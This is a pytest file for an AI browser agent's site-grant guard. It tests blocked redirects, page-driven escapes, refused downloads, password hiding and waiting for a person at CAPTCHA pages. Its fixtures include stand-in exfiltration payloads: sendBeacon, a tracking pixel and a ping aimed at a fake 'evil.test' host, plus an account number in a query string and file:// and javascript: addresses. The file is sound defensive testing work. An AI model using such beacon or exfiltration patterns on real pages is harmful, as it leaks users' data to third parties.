"""P4e E2: the browser engine's guard, offline, against a fake site that records what it receives."""
from __future__ import annotations

import asyncio
import os
import threading
import time
from pathlib import Path

import pytest

from atlas.browser.engine import BrowserEngine, BrowserUnavailable
from atlas.browser.sites import READ, SiteGrants

from .conftest import _BROWSER_CACHE
from .p4e_site import FakeSites

pytestmark = pytest.mark.browser


@pytest.fixture(scope="module")
def sites():
    fake = FakeSites()
    yield fake
    fake.close()


@pytest.fixture
def engine(tmp_path: Path, sites: FakeSites, monkeypatch):
    monkeypatch.setenv("PLAYWRIGHT_BROWSERS_PATH", str(_BROWSER_CACHE))
    SiteGrants(tmp_path).grant("supplier.test", READ)
    eng = BrowserEngine(tmp_path, headless=True, timeout_seconds=10,
                        launch_args=["--host-resolver-rules=MAP *.test 127.0.0.1"])
    sites.received.clear()
    yield eng
    eng.close()


def settle(engine: BrowserEngine, seconds: float = 0.8) -> None:
    engine._call(lambda: __import__("asyncio").sleep(seconds))


def test_a_granted_page_opens_with_element_references(engine, sites):
    result = engine.visit(sites.url("supplier.test", "/bill"))
    assert result["title"] == "Supplier · Your bill"
    assert "Amount due: £42.10" in result["snapshot"]
    assert "[ref=e" in result["snapshot"]
    assert result["blocked"] == []


def test_an_ungranted_site_gets_nothing(engine, sites):
    result = engine.visit(sites.url("evil.test", "/?account=12345678"))
    assert sites.got("evil.test") == []
    assert any("evil.test" in url for url in result["blocked"])


@pytest.mark.parametrize("path", ["/redirect", "/redirect-chain"])
def test_redirects_to_an_ungranted_site_are_stopped_before_they_leave(engine, sites, path):
    result = engine.visit(sites.url("supplier.test", path))
    assert sites.got("evil.test") == []
    assert any("evil.test" in url for url in result["blocked"])


def test_a_granted_redirect_lands(engine, sites):
    result = engine.visit(sites.url("supplier.test", "/redirect-home"))
    assert result["url"].endswith("/bill")


@pytest.mark.parametrize("selector", ["#post", "#js", "#meta", "#blank", "#pop"])
def test_page_driven_escapes_are_stopped(engine, sites, selector):
    """Form post answered with 303, script navigation, meta refresh, target=_blank, window.open + redirect."""
    engine.visit(sites.url("supplier.test", "/bill"))
    sites.received.clear()

    async def click():
        await engine._page.click(selector)

    try:
        engine._call(click)
    except Exception:  # noqa: BLE001 - a blocked navigation can surface as an error
        pass
    settle(engine, 1.5)
    assert sites.got("evil.test") == [], selector
    assert engine._page is not None and "supplier.test" in engine._page.url
    assert len(engine._ctx.pages) == 1  # pop-ups and new tabs were closed


def test_third_party_embeds_still_load(engine, sites):
    engine.visit(sites.url("supplier.test", "/frame"))
    settle(engine)
    assert ("evil.test", "GET", "/embedded") in sites.received


@pytest.mark.parametrize("url", ["file:///etc/hosts", "chrome://settings"])
def test_other_kinds_of_address_are_blocked_by_the_guard(engine, sites, url):
    engine.visit(sites.url("supplier.test", "/bill"))

    async def go():
        try:
            await engine._page.goto(url)
        except Exception:  # noqa: BLE001
            pass
        return engine._page.url

    assert engine._call(go).startswith("http://supplier.test")


@pytest.mark.parametrize("url", ["data:text/html,<h1>x</h1>", "javascript:alert(1)", "about:config", "file:///etc"])
def test_atlas_never_opens_non_web_addresses(engine, url):
    """data: and javascript: aren't network requests, so the guard can't see them: open() refuses them."""
    with pytest.raises(BrowserUnavailable, match="web pages only"):
        engine.visit(url)


def test_taking_over_lifts_the_limits_and_atlas_waits(engine, sites):
    engine.visit(sites.url("supplier.test", "/bill"))
    engine.take_over()
    with pytest.raises(BrowserUnavailable, match="Hand it back"):
        engine.read()

    async def go():
        await engine._page.goto(sites.url("evil.test", "/you-went-here"))

    engine._call(go)  # you can go anywhere while you're in control
    assert sites.got("evil.test")
    engine.hand_back()
    with pytest.raises(BrowserUnavailable, match="isn't on a site you allowed"):
        engine.read()


def test_closing_atlas_tab_stops_the_run_and_the_next_use_starts_fresh(engine, sites):
    stop = threading.Event()
    engine.set_run_stop(stop)
    engine.visit(sites.url("supplier.test", "/bill"))

    async def close_tab():
        await engine._page.close()

    engine._call(close_tab)
    assert stop.wait(5)
    assert engine.state()["closed_by_you"] is True
    result = engine.visit(sites.url("supplier.test", "/bill"))
    assert result["title"] == "Supplier · Your bill"


def test_downloads_are_refused(engine, sites, tmp_path):
    engine.visit(sites.url("supplier.test", "/bill"))

    async def click():
        await engine._page.click("#pdf")

    try:
        engine._call(click)
    except Exception:  # noqa: BLE001
        pass
    settle(engine)
    assert not list(Path(tmp_path).rglob("bill.pdf"))


def test_two_sessions_can_use_it_from_their_own_threads(engine, sites):
    results, errors = [], []

    def use():
        try:
            results.append(engine.visit(sites.url("supplier.test", "/bill"))["title"])
        except Exception as exc:  # noqa: BLE001
            errors.append(exc)

    threads = [threading.Thread(target=use) for _ in range(3)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(60)
    assert errors == [] and results == ["Supplier · Your bill"] * 3


def _fill_and_read(engine, sites, html: str, fills: list[tuple[str, str]]) -> str:
    engine.visit(sites.url("supplier.test", "/bill"))

    async def setup():
        page = engine._page
        await page.set_content(html)
        for selector, value in fills:
            await page.locator(selector).fill(value)

    engine._call(setup)
    return engine.read()["snapshot"]


def test_a_password_inside_a_web_component_is_hidden(engine, sites):
    html = """<div id=host></div><script>
      const root = document.getElementById('host').attachShadow({mode: 'open'});
      root.innerHTML = '<label>Password <input type=password id=pw></label><label>Name <input id=nm></label>';
    </script>"""
    snapshot = _fill_and_read(engine, sites, html, [("#host >> #pw", "hunter2-SHADOW"), ("#host >> #nm", "Navneet")])
    assert "hunter2-SHADOW" not in snapshot
    assert "Navneet" in snapshot


def test_a_short_code_is_hidden_without_mangling_the_page(engine, sites):
    html = "<p>Order 12 of 12</p><label>PIN <input id=pin name=pin></label><label>Qty <input id=q></label>"
    snapshot = _fill_and_read(engine, sites, html, [("#pin", "12"), ("#q", "3")])
    assert "Order 12 of 12" in snapshot        # the page's own text is untouched
    assert 'textbox "PIN"' in snapshot and "(hidden)" in snapshot
    pin_line = next(line for line in snapshot.splitlines() if 'textbox "PIN"' in line)
    assert pin_line.rstrip().endswith(": (hidden)")
    assert '"3"' in snapshot or ": 3" in snapshot  # an ordinary field keeps its value


def test_a_granted_sites_own_background_requests_are_its_own_business(engine, sites):
    """The chosen policy (P4e review, P2 re-rated): the guard stops Atlas's tab from *going* to a site you
    haven't allowed. A page you allowed may still make its own requests elsewhere (scripts, images, beacons,
    pings, prefetch): blocking them would break real sites, and they carry nothing that site doesn't already have.
    The page stays where it is."""
    engine.visit(sites.url("supplier.test", "/bill"))
    port = sites.port

    async def page_scripts():
        await engine._page.set_content(f"""
          <img src="http://evil.test:{port}/pixel.gif?d=page">
          <a id=ping href="#" ping="http://evil.test:{port}/ping">ping</a>
          <script>navigator.sendBeacon('http://evil.test:{port}/beacon', 'page')</script>""")
        await engine._page.click("#ping")
        for _ in range(60):  # pings are sent in the background: wait for them, up to 6 s
            if {"/pixel.gif", "/beacon", "/ping"} <= {p.split("?")[0] for _, _, p in sites.got("evil.test")}:
                break
            await asyncio.sleep(0.1)
        return engine._page.url

    sites.received.clear()
    stayed = engine._call(page_scripts)
    assert "supplier.test" in stayed            # no navigation away
    paths = {path.split("?")[0] for host, _, path in sites.got("evil.test")}
    assert {"/pixel.gif", "/beacon", "/ping"} <= paths  # the site's own requests went out, by design


@pytest.mark.parametrize("html,expected", [
    ("<h1>Our systems have detected unusual traffic</h1><div class=g-recaptcha>I'm not a robot</div>", "check"),
    ("<h1>Verify you are human</h1>", "check"),
    ("<label>Email <input></label><label>Password <input type=password></label>", "sign-in"),
    ("<h1>Your bill</h1><p>Amount due</p>", ""),
])
def test_pages_that_need_a_person_are_noted(engine, sites, html, expected):
    engine.wait_for_person = 1  # a check page waits for you; nobody comes here
    engine.visit(sites.url("supplier.test", "/bill"))

    async def show():
        await engine._page.set_content(html)

    engine._call(show)
    assert engine.read()["needs_person"] == expected


CHECK_PAGE = "<h1>Our systems have detected unusual traffic</h1><div>I'm not a robot</div>"


def _show_check_then(engine, sites, after_seconds: float | None):
    """A human check appears; if after_seconds is set, 'you' complete it then (the page moves on)."""
    engine.visit(sites.url("supplier.test", "/bill"))

    async def show():
        await engine._page.set_content(CHECK_PAGE)

    engine._call(show)
    states: list[dict] = []
    engine.on_state = states.append
    if after_seconds is not None:
        def you_complete_it():
            time.sleep(after_seconds)

            async def solved():
                await engine._page.set_content("<h1>Results</h1><p>Zscaler acquisition</p>")

            engine._call(solved)

        threading.Thread(target=you_complete_it, daemon=True).start()
    return states


def test_atlas_waits_for_you_then_carries_on(engine, sites):
    states = _show_check_then(engine, sites, 2.0)
    started = time.monotonic()
    result = engine.read()
    assert result["person_wait"] == "done" and result["needs_person"] == ""
    assert "Zscaler acquisition" in result["snapshot"]
    assert 1.5 < time.monotonic() - started < 15
    assert any(s.get("waiting_for_you") for s in states)       # the cockpit said "Your turn"
    assert states[-1].get("waiting_for_you") is False           # and stopped saying it


def test_atlas_gives_up_politely_and_never_touches_the_check(engine, sites):
    engine.wait_for_person = 2
    _show_check_then(engine, sites, None)
    result = engine.read()
    assert result["person_wait"] == "gave up" and result["needs_person"] == "check"
    assert engine.state()["waiting_for_you"] is False


def test_stop_ends_the_wait(engine, sites):
    stop = threading.Event()
    engine.set_run_stop(stop)
    _show_check_then(engine, sites, None)
    threading.Timer(1.5, stop.set).start()
    started = time.monotonic()
    result = engine.read()
    assert result["person_wait"] == "gave up" and time.monotonic() - started < 10
